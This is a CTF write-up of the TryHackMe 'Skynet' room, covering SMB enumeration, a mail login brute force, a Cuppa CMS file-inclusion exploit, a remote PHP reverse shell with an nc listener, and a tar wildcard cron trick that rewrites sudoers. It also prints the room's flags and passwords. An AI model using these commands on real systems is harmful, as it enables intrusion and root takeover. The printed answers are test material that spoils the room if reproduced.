# SkyNet

![Terminator](https://www.voxweb.nl/wp-content/uploads/2020/01/Terminator-1920x1080.jpg?x50765)


This is the first CTF I am doing after I completed the Beginners course on TryHackMe.com.
Room URL : https://tryhackme.com/room/skynet



I am a big fan of terminator (at least the early movies, i mean who isn't) so lets go! 

## Local & Target IP
```
	Local IP = 10.14.12.121
	Target IP = 10.10.142.0
```	
### Nmap Results
Initially not Responding to Ping nor nmap, reinitializing VPN fixes it.

Initial Scan : 
	`nmap -A  10.10.175.141 -oN nmap_initial.txt -Pn -v`

Results:
````
PORT    STATE SERVICE     VERSION
22/tcp  open  ssh         OpenSSH 7.2p2 Ubuntu 4ubuntu2.8 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   2048 99:23:31:bb:b1:e9:43:b7:56:94:4c:b9:e8:21:46:c5 (RSA)
|   256 57:c0:75:02:71:2d:19:31:83:db:e4:fe:67:96:68:cf (ECDSA)
|_  256 46:fa:4e:fc:10:a5:4f:57:57:d0:6d:54:f6:c3:4d:fe (ED25519)
80/tcp  open  http        Apache httpd 2.4.18 ((Ubuntu))
| http-methods: 
|_  Supported Methods: POST OPTIONS GET HEAD
|_http-server-header: Apache/2.4.18 (Ubuntu)
|_http-title: Skynet
110/tcp open  pop3        Dovecot pop3d
|_pop3-capabilities: AUTH-RESP-CODE SASL PIPELINING CAPA TOP RESP-CODES UIDL
139/tcp open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
143/tcp open  imap        Dovecot imapd
|_imap-capabilities: ENABLE LITERAL+ IMAP4rev1 have OK listed capabilities Pre-login post-login LOGIN-REFERRALS ID more LOGINDISABLEDA0001 SASL-IR IDLE
445/tcp open  netbios-ssn Samba smbd 4.3.11-Ubuntu (workgroup: WORKGROUP)
Service Info: Host: SKYNET; OS: Linux; CPE: cpe:/o:linux:linux_kernel

Host script results:
|_clock-skew: mean: 1h40m45s, deviation: 2h53m12s, median: 45s
| nbstat: NetBIOS name: SKYNET, NetBIOS user: <unknown>, NetBIOS MAC: <unknown> (unknown)
| Names:
|   SKYNET<00>           Flags: <unique><active>
|   SKYNET<03>           Flags: <unique><active>
|   SKYNET<20>           Flags: <unique><active>
|   \x01\x02__MSBROWSE__\x02<01>  Flags: <group><active>
|   WORKGROUP<00>        Flags: <group><active>
|   WORKGROUP<1d>        Flags: <unique><active>
|_  WORKGROUP<1e>        Flags: <group><active>
| smb-os-discovery: 
|   OS: Windows 6.1 (Samba 4.3.11-Ubuntu)
|   Computer name: skynet
|   NetBIOS computer name: SKYNET\x00
|   Domain name: \x00
|   FQDN: skynet
|_  System time: 2021-07-06T12:17:38-05:00
| smb-security-mode: 
|   account_used: guest
|   authentication_level: user
|   challenge_response: supported
|_  message_signing: disabled (dangerous, but default)
| smb2-security-mode: 
|   2.02: 
|_    Message signing enabled but not required
| smb2-time: 
|   date: 2021-07-06T17:17:38
|_  start_date: N/A
````

## Enumeration of SMB;

The hint is to enumerate Samba; We can see from nmap alot of SMB services are running. Lets use enum4linux to get the initial Enumeration on the Smb share:
	`enum4linux 10.10.142.0 | tee enum4linux.txt`
[Enum4linux.txt ](https://github.com/Talonzor/tryhackme-writups/blob/main/skynet/enum4linux.txt)

Find Anonymous access to SMB Share, lets see what's on there : 
	`smbclient //10.10.142.0/anonymous ./`
		
We find a folder with Logfiles, one of them has actual data and what it seems a list of either usernames or passwords.
there is an attention.txt file in the main directory, lets download it.

		`smb: \>get attention.txt`
There is also a log folder, whats going on there:
```
		smb: \> cd logs\
		smb: \logs\> dir
		  .                                   D        0  Wed Sep 18 00:42:16 2019
		  ..                                  D        0  Thu Nov 26 11:04:00 2020
		  log2.txt                            N        0  Wed Sep 18 00:42:13 2019
		  log1.txt                            N      471  Wed Sep 18 00:41:59 2019
		  log3.txt                            N        0  Wed Sep 18 00:42:16 2019

```
Seems that log1.txt contains some data, lets download it.
	
	`get log1.txt`

## GoBuster & Nikto
Meanwhile we _gobuster_ the Website to see if anything interesting comes up. We do this to easily discover directories and such on a url.

	`gobuster dir -u "http://10.10.142.0:80/" -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt`

Lets run Nikto too to see if gobuster missed anything:
	`nikto  -h http://10.10.142.0 | tee nikto.txt`

From _gobuster_ We notice Squirrel mail is running on this machine. Lets try logging in with the known username "milesdyson" and use the log1.txt as passwords.

We find SquirelMail in Gobuster, so we check it out. We see a login screen so we open the same page in _burp suite_ to easily manipulate the POST We're about to do for the login.

I load the log1.txt passwords in as payloads and iterate over the passwords, we have a hit!

### ###########Answer #1 : 
	_**cyborg007haloterminator**_


## SMB Share Login
Once we have access to the mailbox we notice an email with a plaintext password for the SMB share of milesdyson.

SMB Password for MilesDyson:
	_**)s{A&2Z=F^n_E.B`**_

We look in the SMB share, navigate to notes/ and 
	`get important.txt`
		
When we investigate this file, it points to a BETA CMS folder:

### ###########Answer #2 : 
	_**/45kra24zxs28v3yd**_


The Third question is just a terminology question to get us on the right path.

### ###########Answer #3 : 
	_**Remote File Inclusion**_


## more Gobuster
We check it out, and its a personal page, its referenced as a CMS, so I run gobuster over it once again to discover any hidden folders/pages.
	`gobuster dir -u "http://10.10.142.0/45kra24zxs28v3yd/" -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt`

The only URL that pops up after a full scan is : 
	`http://<IP>/45kra24zxs28v3yd/administrator`

I am trying the previous usernames and passwords on this login form but it wont budge. I investigate the source and see a Javascript call commented out which spawns the Email reset form.

I find a Javascript reference to a reset password form. Decide to abuse that to maybe get a reset paswword link on SquirrelMail. Attempting to reset the email milesdyson@skynet is not working, its not showing up in Squirrel mail. I tried a lot of alternatives and adding random .com/.net behind the email, but nothing is ever received.
###	**Dead End**


### Exploit-DB to the Rescue

Next I looked if there was an known exploit for Cuppa CMS and it showed a remote code execution exploit on www.exploit-db.com:

	`https://www.exploit-db.com/exploits/25971`
Found one! It mentions how to get the Config File (In Base64), so I tried that thinking I could find more credentials or whatever in the config file.

	`http://10.10.142.0/45kra24zxs28v3yd/administrator/alerts/alertConfigField.php?urlConfig=php://filter/convert.base64-encode/resource=../Configuration.php`
		
When we do this, we receive a base64 String, when decoded we find the default configuration:
```
		public $host = "localhost";
		public $db = "cuppa";
		public $user = "root";
		public $password = "password123";
```
Lets save this for later, as the password does not get me into Cuppa CMS right now.


I attempt to read the user flag by guessing the filepath for the user Flag, and got a hit.
	`../../../../../../../../../home/milesdyson/user.txt`
This gives me the user Flag right in my browser!

### ###########Answer #4 : 
	_**7ce5c2109a40f958099283600a9ae807**_


### Reverse PHP shell
Since it can apparently include any file, even from "the internet", I load up the reverse PHP shell file and start a webserver to load it from:

```
	python3 -m http.server 
#meanwhile; open 4444 for the reverse shell.
	rlwrap nc -lvnp 4444
```

I call this URL to activate the reverse shell:
	`http://10.10.142.0/45kra24zxs28v3yd/administrator/alerts/alertConfigField.php?urlConfig=http://<IP>:8000/reverse-shell.php` 

## MySQL data
And we have a www-data shell! With a shell we can see how we can escalate our privilege to root to read the final root flag! Since we still had those Database credentials from before (Configuration.php); I make a local mysql connection to see if we can find anything in mysql

`mysql -h localhost -u root -p`
pw : password123

From localhost i make connection to Database with credentials found in configuration.php
	I found the SuperAdmin Entry and set its password to "21232f297a57a5a743894a0e4a801fc3", i found this online its the default Admin hash.
I logged in as the superuser but it seems this is just an empty shell and it seems i cant do anything with superuser access in the CMS.
###	**DEAD END**


## LinPeas.sh

I ran LinPeas.sh to see if there is anything to Escalate my privilege, I notice that there is a backup.sh running every minute and the Tar is being done in a folder I can control. This allows for a GTFObin trick to do things as root when the Cronjob is executed. I could however for the life of me not figure out how to apply Privilege escalation here so I looked up a writeup.

[GTFObins | TAR](https://gtfobins.github.io/gtfobins/tar/)

This reminds me of the PriVescalation room on TryHackMe which does it similiarly except the .sh is always run from the /home/ directory

[Credit | Kahvi-0](https://github.com/Kahvi-0/Writeups/blob/master/TryHackMe/Skynet.md)

## CronJob Exploit
```
echo 'echo "www-data ALL=(root) NOPASSWD: ALL" > /etc/sudoers' > privesc.sh
echo "/var/www/html"  > "--checkpoint-action=exec=sh privesc.sh"
echo "/var/www/html"  > --checkpoint=1
```
This is a nice and Elegant solution for privilege escalation, maybe i should try to do it with a second reverse shell run from root as the Tutorial next time.
Final Root Flag: 

### ###########Answer #5 :
_**3f0372db24753accc7179a282cd6a949**_


